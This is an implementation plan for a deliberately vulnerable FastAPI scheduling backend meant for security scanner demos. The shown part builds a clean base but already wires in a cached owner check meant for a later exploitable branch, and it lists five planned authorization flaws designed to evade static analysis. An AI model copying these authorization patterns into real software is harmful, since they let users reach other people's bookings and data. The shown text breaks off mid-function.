# bola-example Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Build a clean Python FastAPI scheduling backend (Calendly-for-Teams style) plus five branches that each introduce one realistic, SAST-evading BOLA vulnerability.

**Architecture:** Phase 1 builds the clean base on branch `bola-example/scaffold` (already created, currently has the spec only). Phase 2 creates five vulnerability branches off `bola-example/scaffold`. After scaffold merges to `main`, the vuln branches' base will still be reachable from `main`. Each vuln branch contains a 1–3 line code change plus a `docs/vulnerabilities/<slug>.md` PoC writeup.

**Tech Stack:** FastAPI 0.115.x, SQLAlchemy 2.x, Pydantic v2, SQLite, `python-jose[cryptography]`, `bcrypt`, `python-dotenv`. Python 3.11+.

**Verification:** Manual via `curl` — no automated tests (matches every other subproject in this repo). Each task ends with a verification step using running uvicorn + `curl`.

**Working directory for all tasks:** `/Users/ali/projects/fortiplex/vulnerable-demo-projects/`. All file paths are relative to this root unless absolute.

**Reference spec:** `docs/superpowers/specs/2026-05-05-bola-example-design.md`.

---

## Phase 1 — Clean base on `bola-example/scaffold`

Branch `bola-example/scaffold` is already checked out (created earlier when committing the spec). All Phase 1 tasks add commits to this branch.

### Task 1: Project scaffold (directories, requirements, env, .gitignore, README/CLAUDE skeletons)

**Files:**
- Create: `bola-example/backend/requirements.txt`
- Create: `bola-example/backend/.env.example`
- Create: `bola-example/backend/.gitignore`
- Create: `bola-example/backend/app/__init__.py`
- Create: `bola-example/README.md`
- Create: `bola-example/CLAUDE.md`

- [ ] **Step 1: Create directory structure**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
mkdir -p bola-example/backend/app/{auth,models,schemas,routers}
mkdir -p bola-example/docs/vulnerabilities
touch bola-example/backend/app/__init__.py
touch bola-example/backend/app/auth/__init__.py
touch bola-example/backend/app/models/__init__.py
touch bola-example/backend/app/schemas/__init__.py
touch bola-example/backend/app/routers/__init__.py
```

- [ ] **Step 2: Create `bola-example/backend/requirements.txt`**

```
fastapi==0.115.5
uvicorn==0.32.1
sqlalchemy==2.0.36
pydantic==2.10.3
python-jose[cryptography]==3.3.0
bcrypt==4.2.1
python-dotenv==1.0.1
python-multipart==0.0.17
email-validator==2.2.0
```

- [ ] **Step 3: Create `bola-example/backend/.env.example`**

```
JWT_SECRET=replace-me-with-a-random-32-char-string-or-longer
JWT_ALGORITHM=HS256
JWT_EXPIRATION_MINUTES=1440
DATABASE_URL=sqlite:///./bola.db
```

- [ ] **Step 4: Create `bola-example/backend/.gitignore`**

```
.env
*.db
__pycache__/
*.pyc
.venv/
venv/
```

- [ ] **Step 5: Create `bola-example/CLAUDE.md`**

```markdown
# CLAUDE.md — bola-example

## Purpose

Calendly-for-Teams-style scheduling backend. The `main` branch (once merged) is the clean, authorization-correct base. Five `bola/*` branches each introduce one Broken Object Level Authorization (BOLA) vulnerability chosen specifically to evade conventional and AI-assisted SAST.

**These vulnerabilities are deliberate teaching artifacts.** Before "fixing" any code on a `bola/*` branch, confirm intent with the user — the project's value depends on those bugs being preserved.

## Setup

```bash
cd backend
python -m venv .venv && source .venv/bin/activate
pip install -r requirements.txt
cp .env.example .env  # then edit JWT_SECRET to something random and >=32 chars
python seed_data.py
uvicorn app.main:app --reload
```

API at `http://127.0.0.1:8000`, Swagger at `/docs`.

## Layout

- `app/main.py` — FastAPI app, router wiring
- `app/config.py` — env-driven settings
- `app/database.py` — SQLAlchemy engine + session
- `app/models/` — SQLAlchemy ORM models
- `app/schemas/` — Pydantic request/response models
- `app/auth/` — JWT signing, password hashing
- `app/deps.py` — auth + permission dependency helpers (this is where most BOLA branches modify code)
- `app/routers/` — endpoint handlers grouped by resource
- `seed_data.py` — creates demo users/orgs/event-types/bookings

## Branches

See `README.md` for the index of `bola/*` branches and links to per-branch PoC writeups in `docs/vulnerabilities/`.
```

- [ ] **Step 6: Create `bola-example/README.md`**

```markdown
# bola-example

A Python FastAPI backend modeled on a Calendly-for-Teams scheduling SaaS, plus a set of branches that each introduce one Broken Object Level Authorization (BOLA) vulnerability. Every vuln has a syntactically present authorization check; the bug is in semantic intent. They are chosen to evade conventional SAST and AI-assisted SAST.

**⚠ Do not deploy any branch of this project anywhere public.**

## Setup

See [`CLAUDE.md`](./CLAUDE.md).

## Branches

| Branch | Vulnerability | PoC |
|---|---|---|
| `main` | (clean baseline — no vulns) | — |
| `bola/uuid-slug-skip` | Host-detail endpoint trusts UUID-as-capability | [`docs/vulnerabilities/uuid-slug-skip.md`](docs/vulnerabilities/uuid-slug-skip.md) |
| `bola/parent-only-auth` | Listing checks org membership but not booking host | [`docs/vulnerabilities/parent-only-auth.md`](docs/vulnerabilities/parent-only-auth.md) |
| `bola/cached-owner` | Ownership LRU cache not invalidated on transfer | [`docs/vulnerabilities/cached-owner.md`](docs/vulnerabilities/cached-owner.md) |
| `bola/composite-key-mismatch` | Scoped admin endpoint doesn't verify resource scope | [`docs/vulnerabilities/composite-key-mismatch.md`](docs/vulnerabilities/composite-key-mismatch.md) |
| `bola/share-token-confused-deputy` | Reschedule endpoint uses body-supplied booking_id | [`docs/vulnerabilities/share-token-confused-deputy.md`](docs/vulnerabilities/share-token-confused-deputy.md) |
| `bola/all` | All five merged together (convenience for batch scans) | (see individual PoCs above) |
```

- [ ] **Step 7: Commit**

```bash
git add bola-example/
git commit -m "Add bola-example scaffold (directories, requirements, README, CLAUDE.md)"
```

---

### Task 2: Config and database engine

**Files:**
- Create: `bola-example/backend/app/config.py`
- Create: `bola-example/backend/app/database.py`

- [ ] **Step 1: Create `bola-example/backend/app/config.py`**

```python
import os
from dotenv import load_dotenv

load_dotenv()


class Settings:
    JWT_SECRET: str = os.environ.get("JWT_SECRET", "")
    JWT_ALGORITHM: str = os.environ.get("JWT_ALGORITHM", "HS256")
    JWT_EXPIRATION_MINUTES: int = int(os.environ.get("JWT_EXPIRATION_MINUTES", "1440"))
    DATABASE_URL: str = os.environ.get("DATABASE_URL", "sqlite:///./bola.db")

    def validate(self) -> None:
        if not self.JWT_SECRET:
            raise RuntimeError("JWT_SECRET environment variable is required")
        if len(self.JWT_SECRET) < 32:
            raise RuntimeError("JWT_SECRET must be at least 32 characters")


settings = Settings()
```

- [ ] **Step 2: Create `bola-example/backend/app/database.py`**

```python
from sqlalchemy import create_engine
from sqlalchemy.orm import DeclarativeBase, sessionmaker

from app.config import settings


class Base(DeclarativeBase):
    pass


engine = create_engine(
    settings.DATABASE_URL,
    connect_args={"check_same_thread": False} if settings.DATABASE_URL.startswith("sqlite") else {},
)

SessionLocal = sessionmaker(bind=engine, autoflush=False, autocommit=False)


def get_db():
    db = SessionLocal()
    try:
        yield db
    finally:
        db.close()


def init_db() -> None:
    # Importing models registers them with Base.metadata
    from app import models  # noqa: F401
    Base.metadata.create_all(bind=engine)
```

- [ ] **Step 3: Commit**

```bash
git add bola-example/backend/app/config.py bola-example/backend/app/database.py
git commit -m "Add config and SQLAlchemy database setup"
```

---

### Task 3: SQLAlchemy models

**Files:**
- Create: `bola-example/backend/app/models/__init__.py`
- Create: `bola-example/backend/app/models/user.py`
- Create: `bola-example/backend/app/models/org.py`
- Create: `bola-example/backend/app/models/event_type.py`
- Create: `bola-example/backend/app/models/booking.py`
- Create: `bola-example/backend/app/models/share_link.py`

- [ ] **Step 1: Create `bola-example/backend/app/models/user.py`**

```python
from datetime import datetime, timezone

from sqlalchemy import DateTime, Integer, String
from sqlalchemy.orm import Mapped, mapped_column

from app.database import Base


class User(Base):
    __tablename__ = "users"

    id: Mapped[int] = mapped_column(Integer, primary_key=True)
    email: Mapped[str] = mapped_column(String, unique=True, nullable=False, index=True)
    password_hash: Mapped[str] = mapped_column(String, nullable=False)
    full_name: Mapped[str] = mapped_column(String, nullable=False)
    created_at: Mapped[datetime] = mapped_column(
        DateTime, default=lambda: datetime.now(timezone.utc), nullable=False
    )
```

- [ ] **Step 2: Create `bola-example/backend/app/models/org.py`**

```python
from datetime import datetime, timezone

from sqlalchemy import DateTime, ForeignKey, Integer, String
from sqlalchemy.orm import Mapped, mapped_column

from app.database import Base


class Org(Base):
    __tablename__ = "orgs"

    id: Mapped[int] = mapped_column(Integer, primary_key=True)
    name: Mapped[str] = mapped_column(String, nullable=False)
    slug: Mapped[str] = mapped_column(String, unique=True, nullable=False, index=True)
    created_at: Mapped[datetime] = mapped_column(
        DateTime, default=lambda: datetime.now(timezone.utc), nullable=False
    )


class Membership(Base):
    __tablename__ = "memberships"

    id: Mapped[int] = mapped_column(Integer, primary_key=True)
    user_id: Mapped[int] = mapped_column(ForeignKey("users.id"), nullable=False, index=True)
    org_id: Mapped[int] = mapped_column(ForeignKey("orgs.id"), nullable=False, index=True)
    role: Mapped[str] = mapped_column(String, nullable=False)  # owner|admin|member
    created_at: Mapped[datetime] = mapped_column(
        DateTime, default=lambda: datetime.now(timezone.utc), nullable=False
    )
```

- [ ] **Step 3: Create `bola-example/backend/app/models/event_type.py`**

```python
from sqlalchemy import Boolean, ForeignKey, Integer, String
from sqlalchemy.orm import Mapped, mapped_column

from app.database import Base


class EventType(Base):
    __tablename__ = "event_types"

    id: Mapped[int] = mapped_column(Integer, primary_key=True)
    owner_id: Mapped[int] = mapped_column(ForeignKey("users.id"), nullable=False, index=True)
    org_id: Mapped[int | None] = mapped_column(
        ForeignKey("orgs.id"), nullable=True, index=True
    )
    slug: Mapped[str] = mapped_column(String, nullable=False)
    title: Mapped[str] = mapped_column(String, nullable=False)
    duration_min: Mapped[int] = mapped_column(Integer, nullable=False, default=30)
    description: Mapped[str] = mapped_column(String, nullable=False, default="")
    is_active: Mapped[bool] = mapped_column(Boolean, nullable=False, default=True)
```

- [ ] **Step 4: Create `bola-example/backend/app/models/booking.py`**

```python
import uuid
from datetime import datetime, timezone

from sqlalchemy import DateTime, ForeignKey, Integer, String
from sqlalchemy.orm import Mapped, mapped_column

from app.database import Base


def _new_uuid() -> str:
    return str(uuid.uuid4())


class Booking(Base):
    __tablename__ = "bookings"

    id: Mapped[int] = mapped_column(Integer, primary_key=True)
    public_uuid: Mapped[str] = mapped_column(
        String, unique=True, nullable=False, index=True, default=_new_uuid
    )
    event_type_id: Mapped[int] = mapped_column(
        ForeignKey("event_types.id"), nullable=False, index=True
    )
    host_id: Mapped[int] = mapped_column(ForeignKey("users.id"), nullable=False, index=True)
    invitee_email: Mapped[str] = mapped_column(String, nullable=False)
    invitee_name: Mapped[str] = mapped_column(String, nullable=False, default="")
    scheduled_at: Mapped[datetime] = mapped_column(DateTime, nullable=False)
    status: Mapped[str] = mapped_column(String, nullable=False, default="confirmed")
    notes: Mapped[str] = mapped_column(String, nullable=False, default="")
    created_at: Mapped[datetime] = mapped_column(
        DateTime, default=lambda: datetime.now(timezone.utc), nullable=False
    )
```

- [ ] **Step 5: Create `bola-example/backend/app/models/share_link.py`**

```python
import secrets
from datetime import datetime, timezone

from sqlalchemy import DateTime, ForeignKey, Integer, String
from sqlalchemy.orm import Mapped, mapped_column

from app.database import Base


def _new_token() -> str:
    return secrets.token_urlsafe(32)


class ShareLink(Base):
    __tablename__ = "share_links"

    id: Mapped[int] = mapped_column(Integer, primary_key=True)
    token: Mapped[str] = mapped_column(
        String, unique=True, nullable=False, index=True, default=_new_token
    )
    booking_id: Mapped[int] = mapped_column(
        ForeignKey("bookings.id"), nullable=False, index=True
    )
    purpose: Mapped[str] = mapped_column(String, nullable=False)  # view|cancel|reschedule
    expires_at: Mapped[datetime] = mapped_column(DateTime, nullable=False)
    used_at: Mapped[datetime | None] = mapped_column(DateTime, nullable=True)
    created_by: Mapped[int] = mapped_column(ForeignKey("users.id"), nullable=False)
    created_at: Mapped[datetime] = mapped_column(
        DateTime, default=lambda: datetime.now(timezone.utc), nullable=False
    )
```

- [ ] **Step 6: Create `bola-example/backend/app/models/__init__.py`**

```python
from app.models.booking import Booking
from app.models.event_type import EventType
from app.models.org import Membership, Org
from app.models.share_link import ShareLink
from app.models.user import User

__all__ = ["Booking", "EventType", "Membership", "Org", "ShareLink", "User"]
```

- [ ] **Step 7: Verify imports work**

```bash
cd bola-example/backend
python -c "from app.database import init_db; print('models load OK')"
```

Expected: prints `models load OK`. (Don't run `init_db` yet — JWT_SECRET isn't set.)

- [ ] **Step 8: Commit**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git add bola-example/backend/app/models/
git commit -m "Add SQLAlchemy models: User, Org, Membership, EventType, Booking, ShareLink"
```

---

### Task 4: Pydantic schemas

**Files:**
- Create: `bola-example/backend/app/schemas/__init__.py` (leave empty)
- Create: `bola-example/backend/app/schemas/auth.py`
- Create: `bola-example/backend/app/schemas/org.py`
- Create: `bola-example/backend/app/schemas/event_type.py`
- Create: `bola-example/backend/app/schemas/booking.py`
- Create: `bola-example/backend/app/schemas/share_link.py`

- [ ] **Step 1: Create `bola-example/backend/app/schemas/auth.py`**

```python
from pydantic import BaseModel  # noqa (EmailStr not used — .test/.example/.invalid TLDs are RFC-reserved and rejected by email-validator, breaking the seeded demo accounts)


class SignupRequest(BaseModel):
    email: str
    password: str
    full_name: str


class LoginRequest(BaseModel):
    email: str
    password: str


class TokenResponse(BaseModel):
    access_token: str
    token_type: str = "bearer"


class UserResponse(BaseModel):
    id: int
    email: str
    full_name: str

    model_config = {"from_attributes": True}
```

- [ ] **Step 2: Create `bola-example/backend/app/schemas/org.py`**

```python
from pydantic import BaseModel


class OrgCreate(BaseModel):
    name: str
    slug: str


class OrgResponse(BaseModel):
    id: int
    name: str
    slug: str

    model_config = {"from_attributes": True}


class MembershipCreate(BaseModel):
    user_id: int
    role: str = "member"  # owner|admin|member


class MembershipResponse(BaseModel):
    id: int
    user_id: int
    org_id: int
    role: str

    model_config = {"from_attributes": True}
```

- [ ] **Step 3: Create `bola-example/backend/app/schemas/event_type.py`**

```python
from pydantic import BaseModel


class EventTypeCreate(BaseModel):
    slug: str
    title: str
    duration_min: int = 30
    description: str = ""


class EventTypeUpdate(BaseModel):
    title: str | None = None
    duration_min: int | None = None
    description: str | None = None
    is_active: bool | None = None


class EventTypeResponse(BaseModel):
    id: int
    owner_id: int
    org_id: int | None
    slug: str
    title: str
    duration_min: int
    description: str
    is_active: bool

    model_config = {"from_attributes": True}


class EventTypeTransferRequest(BaseModel):
    new_owner_id: int
```

- [ ] **Step 4: Create `bola-example/backend/app/schemas/booking.py`**

```python
from datetime import datetime

from pydantic import BaseModel  # noqa (EmailStr not used — .test/.example/.invalid TLDs are RFC-reserved and rejected by email-validator, breaking the seeded demo accounts)


class BookingCreate(BaseModel):
    invitee_email: str
    invitee_name: str = ""
    scheduled_at: datetime


class BookingPublicResponse(BaseModel):
    public_uuid: str
    scheduled_at: datetime
    invitee_name: str
    status: str

    model_config = {"from_attributes": True}


class BookingHostResponse(BaseModel):
    id: int
    public_uuid: str
    event_type_id: int
    host_id: int
    invitee_email: str
    invitee_name: str
    scheduled_at: datetime
    status: str
    notes: str

    model_config = {"from_attributes": True}


class BookingUpdate(BaseModel):
    notes: str | None = None
    status: str | None = None
```

- [ ] **Step 5: Create `bola-example/backend/app/schemas/share_link.py`**

```python
from datetime import datetime

from pydantic import BaseModel


class ShareLinkCreate(BaseModel):
    purpose: str  # view|cancel|reschedule
    expires_in_minutes: int = 60 * 24 * 7  # 7 days default


class ShareLinkResponse(BaseModel):
    token: str
    purpose: str
    expires_at: datetime

    model_config = {"from_attributes": True}


class RescheduleRequest(BaseModel):
    booking_id: int  # Multi-meeting reschedule pages reference the target by id.
    new_time: datetime
```

- [ ] **Step 6: Commit**

```bash
git add bola-example/backend/app/schemas/
git commit -m "Add Pydantic schemas for auth, orgs, event types, bookings, share links"
```

---

### Task 5: Auth (JWT, password hashing)

**Files:**
- Create: `bola-example/backend/app/auth/__init__.py` (leave empty)
- Create: `bola-example/backend/app/auth/passwords.py`
- Create: `bola-example/backend/app/auth/jwt_handler.py`

- [ ] **Step 1: Create `bola-example/backend/app/auth/passwords.py`**

```python
import bcrypt


def hash_password(password: str) -> str:
    return bcrypt.hashpw(password.encode("utf-8"), bcrypt.gensalt()).decode("utf-8")


def verify_password(password: str, hashed: str) -> bool:
    return bcrypt.checkpw(password.encode("utf-8"), hashed.encode("utf-8"))
```

- [ ] **Step 2: Create `bola-example/backend/app/auth/jwt_handler.py`**

```python
from datetime import datetime, timedelta, timezone

from jose import JWTError, jwt

from app.config import settings


def create_access_token(user_id: int) -> str:
    expire = datetime.now(timezone.utc) + timedelta(minutes=settings.JWT_EXPIRATION_MINUTES)
    payload = {"sub": str(user_id), "exp": expire}
    return jwt.encode(payload, settings.JWT_SECRET, algorithm=settings.JWT_ALGORITHM)


def decode_access_token(token: str) -> dict | None:
    try:
        return jwt.decode(token, settings.JWT_SECRET, algorithms=[settings.JWT_ALGORITHM])
    except JWTError:
        return None
```

- [ ] **Step 3: Commit**

```bash
git add bola-example/backend/app/auth/
git commit -m "Add JWT signing and bcrypt password hashing helpers"
```

---

### Task 6: Permission dependencies (`deps.py`)

**Files:**
- Create: `bola-example/backend/app/deps.py`

- [ ] **Step 1: Create `bola-example/backend/app/deps.py`**

```python
from functools import lru_cache

from fastapi import Depends, HTTPException, status
from fastapi.security import HTTPAuthorizationCredentials, HTTPBearer
from sqlalchemy.orm import Session

from app.auth.jwt_handler import decode_access_token
from app.database import get_db
from app.models import Booking, EventType, Membership, ShareLink, User

bearer_scheme = HTTPBearer(auto_error=True)


def get_current_user(
    creds: HTTPAuthorizationCredentials = Depends(bearer_scheme),
    db: Session = Depends(get_db),
) -> User:
    payload = decode_access_token(creds.credentials)
    if not payload or "sub" not in payload:
        raise HTTPException(status_code=401, detail="Invalid token")
    user = db.get(User, int(payload["sub"]))
    if not user:
        raise HTTPException(status_code=401, detail="User not found")
    return user


def require_org_member(org_id: int):
    def _dep(
        current_user: User = Depends(get_current_user),
        db: Session = Depends(get_db),
    ) -> Membership:
        membership = (
            db.query(Membership)
            .filter(Membership.org_id == org_id, Membership.user_id == current_user.id)
            .first()
        )
        if not membership:
            raise HTTPException(status_code=404, detail="Org not found")
        return membership

    return _dep


def require_org_admin(org_id: int):
    def _dep(
        current_user: User = Depends(get_current_user),
        db: Session = Depends(get_db),
    ) -> Membership:
        membership = (
            db.query(Membership)
            .filter(Membership.org_id == org_id, Membership.user_id == current_user.id)
            .first()
        )
        if not membership:
            raise HTTPException(status_code=404, detail="Org not found")
        if membership.role not in ("owner", "admin"):
            raise HTTPException(status_code=403, detail="Admin role required")
        return membership

    return _dep


@lru_cache(maxsize=1024)
def _get_event_type_owner(event_type_id: int, _engine_id: int = 0) -> int | None:
    """Cached lookup of event_type.owner_id. _engine_id allows test isolation by varying the key."""
    from app.database import SessionLocal

    with SessionLocal() as db:
        et = db.get(EventType, event_type_id)
        return et.owner_id if et else None


def _invalidate_event_type_owner_cache() -> None:
    _get_event_type_owner.cache_clear()


def require_event_type_owner_or_org_admin(
    event_type_id: int,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
) -> EventType:
    """Used for write/delete/transfer on an event type."""
    et = db.get(EventType, event_type_id)
    if not et:
        raise HTTPException(status_code=404, detail="Event type not found")
    cached_owner_id = _get_event_type_owner(event_type_id)
    if cached_owner_id == current_user.id:
        return et
    if et.org_id is not None:
        membership = (
            db.query(Membership)
            .filter(
                Membership.org_id == et.org_id,
                Membership.user_id == current_user.id,
                Membership.role.in_(("owner", "admin")),
            )
            .first()
        )
        if membership:
            return et
    raise HTTPException(status_code=403, detail="Not authorized")


def require_event_type_accessible(
    event_type_id: int,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
) -> EventType:
    """Used for read/list (looser): any org member can access team event types."""
    et = db.get(EventType, event_type_id)
    if not et:
        raise HTTPException(status_code=404, detail="Event type not found")
    if et.owner_id == current_user.id:
        return et
    if et.org_id is not None:
        membership = (
            db.query(Membership)
            .filter(
                Membership.org_id == et.org_id,
                Membership.user_id == current_user.id,
            )
            .first()
        )
        if membership:
            return et
    raise HTTPException(status_code=403, detail="Not authorized")


def require_booking_host(
    booking_id: int,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
) -> Booking:
    booking = db.get(Booking, booking_id)
    if not booking:
        raise HTTPException(status_code=404, detail="Booking not found")
    if booking.host_id != current_user.id:
        raise HTTPException(status_code=403, detail="Not the booking host")
    return booking


def require_valid_share_token(token: str, expected_purpose: str, db: Session) -> ShareLink:
    from datetime import datetime, timezone

    link = db.query(ShareLink).filter(ShareLink.token == token).first()
    if not link:
        raise HTTPException(status_code=404, detail="Invalid token")
    # SQLite returns naive datetimes from DateTime columns; normalize to UTC
    # before comparing against the tz-aware "now" or this raises TypeError.
    expires_at = link.expires_at
    if expires_at.tzinfo is None:
        expires_at = expires_at.replace(tzinfo=timezone.utc)
    if expires_at < datetime.now(timezone.utc):
        raise HTTPException(status_code=403, detail="Token expired")
    if link.used_at is not None:
        raise HTTPException(status_code=403, detail="Token already used")
    if link.purpose != expected_purpose:
        raise HTTPException(status_code=403, detail="Token purpose mismatch")
    return link
```

- [ ] **Step 2: Commit**

```bash
git add bola-example/backend/app/deps.py
git commit -m "Add auth/permission dependencies (deps.py)"
```

---

### Task 7: Auth router (signup/login/me)

**Files:**
- Create: `bola-example/backend/app/routers/auth.py`

- [ ] **Step 1: Create `bola-example/backend/app/routers/auth.py`**

```python
from fastapi import APIRouter, Depends, HTTPException
from sqlalchemy.orm import Session

from app.auth.jwt_handler import create_access_token
from app.auth.passwords import hash_password, verify_password
from app.database import get_db
from app.deps import get_current_user
from app.models import User
from app.schemas.auth import LoginRequest, SignupRequest, TokenResponse, UserResponse

router = APIRouter(prefix="/api/v1/auth", tags=["auth"])


@router.post("/signup", response_model=UserResponse)
def signup(payload: SignupRequest, db: Session = Depends(get_db)):
    if db.query(User).filter(User.email == payload.email).first():
        raise HTTPException(status_code=409, detail="Email already registered")
    user = User(
        email=payload.email,
        password_hash=hash_password(payload.password),
        full_name=payload.full_name,
    )
    db.add(user)
    db.commit()
    db.refresh(user)
    return user


@router.post("/login", response_model=TokenResponse)
def login(payload: LoginRequest, db: Session = Depends(get_db)):
    user = db.query(User).filter(User.email == payload.email).first()
    if not user or not verify_password(payload.password, user.password_hash):
        raise HTTPException(status_code=401, detail="Invalid credentials")
    return TokenResponse(access_token=create_access_token(user.id))


@router.get("/me", response_model=UserResponse)
def me(current_user: User = Depends(get_current_user)):
    return current_user
```

- [ ] **Step 2: Commit**

```bash
git add bola-example/backend/app/routers/auth.py
git commit -m "Add auth router (signup, login, me)"
```

---

### Task 8: Orgs router

**Files:**
- Create: `bola-example/backend/app/routers/orgs.py`

- [ ] **Step 1: Create `bola-example/backend/app/routers/orgs.py`**

```python
from fastapi import APIRouter, Depends, HTTPException, Path
from sqlalchemy.orm import Session

from app.database import get_db
from app.deps import get_current_user, require_org_admin, require_org_member
from app.models import Membership, Org, User
from app.schemas.org import (
    MembershipCreate,
    MembershipResponse,
    OrgCreate,
    OrgResponse,
)

router = APIRouter(prefix="/api/v1/orgs", tags=["orgs"])


@router.post("", response_model=OrgResponse)
def create_org(
    payload: OrgCreate,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    if db.query(Org).filter(Org.slug == payload.slug).first():
        raise HTTPException(status_code=409, detail="Slug taken")
    org = Org(name=payload.name, slug=payload.slug)
    db.add(org)
    db.flush()
    db.add(Membership(user_id=current_user.id, org_id=org.id, role="owner"))
    db.commit()
    db.refresh(org)
    return org


@router.get("", response_model=list[OrgResponse])
def list_my_orgs(
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    return (
        db.query(Org)
        .join(Membership, Membership.org_id == Org.id)
        .filter(Membership.user_id == current_user.id)
        .all()
    )


@router.get("/{org_id}", response_model=OrgResponse)
def get_org(
    org_id: int = Path(...),
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    membership = (
        db.query(Membership)
        .filter(Membership.org_id == org_id, Membership.user_id == current_user.id)
        .first()
    )
    if not membership:
        raise HTTPException(status_code=404, detail="Org not found")
    org = db.get(Org, org_id)
    return org


@router.post("/{org_id}/members", response_model=MembershipResponse)
def add_member(
    org_id: int,
    payload: MembershipCreate,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    # Inline admin check (can't use require_org_admin factory inside Depends with path param easily)
    caller_membership = (
        db.query(Membership)
        .filter(Membership.org_id == org_id, Membership.user_id == current_user.id)
        .first()
    )
    if not caller_membership:
        raise HTTPException(status_code=404, detail="Org not found")
    if caller_membership.role not in ("owner", "admin"):
        raise HTTPException(status_code=403, detail="Admin role required")
    if not db.get(User, payload.user_id):
        raise HTTPException(status_code=404, detail="User not found")
    if (
        db.query(Membership)
        .filter(Membership.org_id == org_id, Membership.user_id == payload.user_id)
        .first()
    ):
        raise HTTPException(status_code=409, detail="Already a member")
    if payload.role not in ("owner", "admin", "member"):
        raise HTTPException(status_code=422, detail="Invalid role")
    m = Membership(user_id=payload.user_id, org_id=org_id, role=payload.role)
    db.add(m)
    db.commit()
    db.refresh(m)
    return m


@router.delete("/{org_id}/members/{user_id}")
def remove_member(
    org_id: int,
    user_id: int,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    caller_membership = (
        db.query(Membership)
        .filter(Membership.org_id == org_id, Membership.user_id == current_user.id)
        .first()
    )
    if not caller_membership:
        raise HTTPException(status_code=404, detail="Org not found")
    if caller_membership.role not in ("owner", "admin"):
        raise HTTPException(status_code=403, detail="Admin role required")
    target = (
        db.query(Membership)
        .filter(Membership.org_id == org_id, Membership.user_id == user_id)
        .first()
    )
    if not target:
        raise HTTPException(status_code=404, detail="Membership not found")
    db.delete(target)
    db.commit()
    return {"deleted": True}
```

- [ ] **Step 2: Commit**

```bash
git add bola-example/backend/app/routers/orgs.py
git commit -m "Add orgs router (create, list, get, add/remove members)"
```

---

### Task 9: Event types router

**Files:**
- Create: `bola-example/backend/app/routers/event_types.py`

- [ ] **Step 1: Create `bola-example/backend/app/routers/event_types.py`**

```python
from fastapi import APIRouter, Depends, HTTPException
from sqlalchemy.orm import Session

from app.database import get_db
from app.deps import (
    _invalidate_event_type_owner_cache,
    get_current_user,
    require_event_type_accessible,
    require_event_type_owner_or_org_admin,
)
from app.models import Booking, EventType, Membership, User
from app.schemas.booking import BookingHostResponse
from app.schemas.event_type import (
    EventTypeCreate,
    EventTypeResponse,
    EventTypeTransferRequest,
    EventTypeUpdate,
)

router = APIRouter(prefix="/api/v1", tags=["event-types"])


@router.post("/event-types", response_model=EventTypeResponse)
def create_personal_event_type(
    payload: EventTypeCreate,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    et = EventType(
        owner_id=current_user.id,
        org_id=None,
        slug=payload.slug,
        title=payload.title,
        duration_min=payload.duration_min,
        description=payload.description,
    )
    db.add(et)
    db.commit()
    db.refresh(et)
    return et


@router.post("/orgs/{org_id}/event-types", response_model=EventTypeResponse)
def create_team_event_type(
    org_id: int,
    payload: EventTypeCreate,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    if not (
        db.query(Membership)
        .filter(Membership.org_id == org_id, Membership.user_id == current_user.id)
        .first()
    ):
        raise HTTPException(status_code=404, detail="Org not found")
    et = EventType(
        owner_id=current_user.id,
        org_id=org_id,
        slug=payload.slug,
        title=payload.title,
        duration_min=payload.duration_min,
        description=payload.description,
    )
    db.add(et)
    db.commit()
    db.refresh(et)
    return et


@router.get("/event-types/{event_type_id}", response_model=EventTypeResponse)
def get_event_type(
    event_type_id: int,
    et: EventType = Depends(require_event_type_accessible),
):
    return et


@router.patch("/event-types/{event_type_id}", response_model=EventTypeResponse)
def update_event_type(
    event_type_id: int,
    payload: EventTypeUpdate,
    et: EventType = Depends(require_event_type_owner_or_org_admin),
    db: Session = Depends(get_db),
):
    for field, value in payload.model_dump(exclude_unset=True).items():
        setattr(et, field, value)
    db.commit()
    db.refresh(et)
    _invalidate_event_type_owner_cache()
    return et


@router.patch("/orgs/{org_id}/event-types/{event_type_id}", response_model=EventTypeResponse)
def update_org_event_type(
    org_id: int,
    event_type_id: int,
    payload: EventTypeUpdate,
    current_user: User = Depends(get_current_user),
    db: Session = Depends(get_db),
):
    membership = (
        db.query(Membership)
        .filter(Membership.org_id == org_id, Membership.user_id == current_user.id)
        .first()
    )
    if not membership:
        raise HTTPException(status_code=404, detail="Org not found")
    if membership.role not in ("owner", "admin"):
        raise HTTPException(status_code=403, detail="Admin role required")
    et = db.get(EventType, event_type_id)
    if not et:
        raise HTTPException(status_code=404, detail="Event type not found")
    if et.org_id != org_id:
        raise HTTPException(status_code=404, detail="Event type not found in this org")
    for field, value in payload.model_dump(exclude_unset=True).items():
        setattr(et, field, value)
    db.commit()
    db.refresh(et)
    _invalidate_event_type_owner_cache()
    return et


@router.delete("/event-types/{event_type_id}")
def delete_event_type(
    event_type_id: int,
    et: EventType = Depends(require_event_type_owner_or_org_admin),
    db: Session = Depends(get_db),
):
    db.delete(et)
    db.commit()
    _invalidate_event_type_owner_cache()
    return {"deleted": True}


@router.post("/event-types/{event_type_id}/transfer", response_model=EventTypeResponse)
def transfer_event_type(
    event_type_id: int,
    payload: EventTypeTransferRequest,
    et: EventType = Depends(require_event_type_owner_or_org_admin),
    db: Session = Depends(get_db),
):
    # transfer goes through the cache-checking dep so branch 3 (cached-owner)
    # has a natural path to exploit: PATCH warms+invalidates the cache, then transfer's
    # dep re-warms it (with the OLD owner), and the vulnerable transfer skips the
    # invalidate, leaving stale state.
    new_owner = db.get(User, payload.new_owner_id)
    if not new_owner:
        raise HTTPException(status_code=404, detail="Target user not found")
    et.owner_id = payload.new_owner_id
    db.commit()
    db.refresh(et)
